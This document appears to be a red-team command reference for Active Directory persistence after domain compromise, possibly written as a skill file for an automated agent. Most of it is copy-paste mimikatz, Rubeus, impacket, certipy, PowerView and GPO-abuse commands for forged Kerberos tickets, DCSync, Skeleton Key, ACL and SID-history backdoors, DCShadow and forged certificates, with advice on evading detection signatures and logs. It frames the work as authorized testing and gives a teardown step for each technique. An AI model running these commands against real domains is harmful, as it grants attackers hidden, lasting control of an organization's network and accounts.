# AD Persistence Command Arsenal — `godmode-ad-persistence`

Exhaustive, copy-paste set for **authorized, post-DA** persistence testing. `SKILL.md` carries the methodology; this file is the long tail. **Every mechanism below is paired with its teardown** — persistence in an engagement must be removable, logged, and torn down at the end. Pick the single least-detectable mechanism that proves re-entry; do not stack many. Replace `corp.local`, `S-1-5-21-...` (domain SID), `dc01`, key material placeholders.

Legend: **survives pw reset** / **survives krbtgt rotation** / **reboot-killed** noted per item — these decide remediation completeness.

> Do not use the classic 10-year lifetime, RC4, or a non-existent username — those are known signatures. Use realistic lifetimes, AES, and a real privileged username, or use Diamond/Sapphire.

---

## 1. Golden Ticket (forged TGT via krbtgt) — survives pw reset; killed by **2× krbtgt rotation**

```text
# mimikatz — prefer AES256 over RC4 for OPSEC; realistic lifetimes
kerberos::golden /user:realadmin /domain:corp.local /sid:S-1-5-21-... /aes256:<krbtgt_aes256> /ptt
# Rubeus
Rubeus.exe golden /aes256:<krbtgt_aes256> /user:realadmin /domain:corp.local /sid:S-1-5-21-... /ptt
# impacket — offline .ccache (no DC contact to forge)
ticketer.py -aesKey <krbtgt_aes256> -domain-sid S-1-5-21-... -domain corp.local realadmin
export KRB5CCNAME=realadmin.ccache
```
**Teardown:** golden tickets are not objects — they expire with their (realistic) lifetime. For full invalidation the blue team rotates **krbtgt twice** (with the correct interval). Record the ticket's user/SID/lifetime/key so they can confirm eviction.

---

## 2. Silver Ticket (forged TGS for one service) — survives pw reset of *other* accounts; quiet (no DC contact)

```text
# Needs the target service/machine account hash. Scoped to one service on one host.
kerberos::golden /user:realadmin /domain:corp.local /sid:S-1-5-21-... /target:host.corp.local /service:cifs /rc4:<machine_or_svc_hash> /ptt
# Rubeus
Rubeus.exe silver /service:cifs/host.corp.local /rc4:<hash> /user:realadmin /domain:corp.local /sid:S-1-5-21-... /ptt
```
**Teardown:** reset the **service/machine account password** that backs the key (rotates the computer account). Record service, host, and the account whose hash was used.

---

## 3. Diamond & Sapphire Tickets — evade golden heuristics; killed by **2× krbtgt rotation**

```text
# Diamond: request a REAL TGT, decrypt/modify its PAC with the krbtgt key, re-encrypt
Rubeus.exe diamond /krbkey:<krbtgt_aes256> /user:lowpriv /password:<pw> /enctype:aes /ticketuser:realadmin /domain:corp.local /dc:dc01 /ptt
# Sapphire: source the PAC from a privileged account via S4U2self+U2U (fully legit-looking PAC)
ticketer.py -request -impersonate realadmin -domain corp.local -user lowpriv -password <pw> -aesKey <krbtgt_aes256> -domain-sid S-1-5-21-... realadmin
```
**Teardown:** same as golden — krbtgt rotated twice. These inherit real ticket fields, so they are harder to spot; note that in the report.

---

## 4. DCSync-on-demand — survives pw resets of individual users; needs replication rights

```bash
# If you hold Get-Changes / Get-Changes-All, re-pull any hash anytime (no planted ticket)
secretsdump.py -just-dc-user krbtgt 'corp.local/attacker:pass@dc01'       # (GATE)
nxc smb dc01 -u attacker -p pass --ntds                                   # DRSUAPI
```
**Teardown:** remove the replication ACE you rely on (if you planted one — see §8). Pulling hashes with legitimately-held rights plants nothing, but note the identity used.

---

## 5. DSRM network logon — persistent local-to-DC backdoor

```text
# On a DC: allow the DSRM local admin to log on over the network
reg add "HKLM\System\CurrentControlSet\Control\Lsa" /v DsrmAdminLogonBehavior /t REG_DWORD /d 2
# Use it: the DSRM account's hash works as a local admin on the DC (pass-the-hash)
```
**Teardown:** set `DsrmAdminLogonBehavior` back to `0` (or delete the value) **and** reset the DSRM password. Record the registry change.

---

## 6. Skeleton Key — in-memory LSASS patch; **reboot-killed**; invasive

```text
misc::skeleton        # mimikatz, on a DC: a master password ("mimikatz") now works for any account
```
**Teardown:** **reboot the DC** (clears the LSASS patch). Highly invasive and loud — document rather than deploy unless the objective truly requires it. Flag it as a reboot-removable but high-risk mechanism.

---

## 7. AdminSDHolder / SDProp — re-grants Tier-0 rights every ~60 min; survives group removal

```powershell
# Add an ACE granting your principal rights on the AdminSDHolder object; SDProp re-stamps it onto
# all protected (Tier-0) groups. Even if removed from Domain Admins you can re-add yourself.
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=corp,DC=local' -PrincipalIdentity attacker -Rights All
```
**Teardown:** remove the ACE from AdminSDHolder, then remove the propagated ACE from each Tier-0 object (or wait one SDProp cycle after cleaning AdminSDHolder and verify). Record the exact ACE (principal + rights + object).

---

## 8. DACL / replication-rights backdoors — hide in ACLs; survive pw resets

```powershell
# DCSync rights on the domain head (Get-Changes + Get-Changes-All) for a controlled user
Add-DomainObjectAcl -TargetIdentity 'DC=corp,DC=local' -PrincipalIdentity attacker -Rights DCSync
# WriteDACL / GenericAll / WriteOwner on a privileged group or user (see godmode-ad-acl-abuse)
Add-DomainObjectAcl -TargetIdentity 'Domain Admins' -PrincipalIdentity attacker -Rights WriteDacl
```
```bash
# Linux equivalents (bloodyAD)
bloodyAD -u user -p pass -d corp.local --host dc01 add dcsync attacker
```
**Teardown:** remove each ACE you added (`Remove-DomainObjectAcl` / `bloodyAD remove dcsync`). These are the easiest persistence to forget — log every object+principal+right.

---

## 9. SID History injection — invisible privilege; survives pw reset

```text
# Add a privileged (or cross-domain Enterprise Admin) SID to a controlled account's sIDHistory
# via DCShadow (quiet) or mimikatz sid::patch + sid::add (needs DC/DA)
mimikatz: sid::add /sam:lowuser /new:S-1-5-21-...-512     # add Domain Admins SID to lowuser
```
**Teardown:** clear `sIDHistory` on the account (`Set-ADUser -Replace`/ldap clear). Record the injected SID.

---

## 10. DCShadow — register a rogue DC to push stealthy directory changes (quiet persistence delivery)

```text
# mimikatz (two sessions, both on the attacker host with DA/replication rights):
#   session 1 (SYSTEM): push the change — e.g. add SID history or an ACE WITHOUT touching a real DC's logs
lsadump::dcshadow /object:lowuser /attribute:sIDHistory /value:S-1-5-21-...-519
#   session 2 (DA):     commit it
lsadump::dcshadow /push
```
DCShadow writes via replication, so the change does **not** appear in the target DC's normal object-modification logs the same way — it is a *delivery mechanism* for §7/§8/§9. See `godmode-dcsync-dcshadow`.
**Teardown:** revert whatever attribute/ACE you pushed (same teardown as the underlying mechanism); de-register the rogue DC object if one persisted.

---

## 11. Certificate-based persistence (ADCS) — survives pw AND **krbtgt rotation**

```bash
# Golden certificate: forge with a stolen CA key, or enroll as a privileged principal
certipy forge -ca-pfx CA.pfx -upn administrator@corp.local -out admin.pfx     # if you have the CA key
certipy req  -u user@corp.local -p pass -ca 'corp-CA' -template 'User' -upn administrator@corp.local  # ESC1-style
# Use the cert for PKINIT for its full validity (often years)
certipy auth -pfx admin.pfx -dc-ip DC_IP
```
**Teardown:** krbtgt rotation does NOT invalidate either kind. **Enrolled** cert (`certipy req`): revoke it at the CA by serial. **Forged** cert (`certipy forge`): it was never issued, so the CA database has no record and revocation cannot evict it; it stays usable while the CA cert is valid and in `NTAuthCertificates`. Eviction = rotate the CA key/certificate, remove the old CA cert from `NTAuthCertificates`, reissue legitimate certs (Certified Pre-Owned, BH USA 2021). In a lab, delete the forged PFX and record that the CA key was handled. Record the cert serial (or forged subject/UPN), template, and UPN. Flag prominently — this is the persistence most often missed in remediation.

---

## 12. GPO / scheduled-task / logon persistence — high-impact, well-logged

```bash
# Malicious GPO (startup script / scheduled task / Restricted Groups add-to-local-admins)
pygpoabuse.py corp.local/attacker:pass -gpo-id <GUID> -command 'net localgroup administrators attacker /add'
# SharpGPOAbuse (Windows)
SharpGPOAbuse.exe --AddComputerTask --TaskName Update --Author corp\admin --Command cmd.exe --Arguments "/c ..." --GPOName "Default Domain Policy"
```
**Teardown:** remove the GPO link / revert the GPO to its prior state (keep a backup of the original), delete the scheduled task/startup script, and remove any local-admin membership added. Record the GPO GUID and every change.

---

## 13. Artifact log template (fill for the report)

```text
mechanism | object/principal | attribute/right/key | lifetime | survives pw-reset? | survives krbtgt? | teardown done? | timestamp
```
Demonstrate re-entry **once**, log it here, and tear everything down at engagement end.
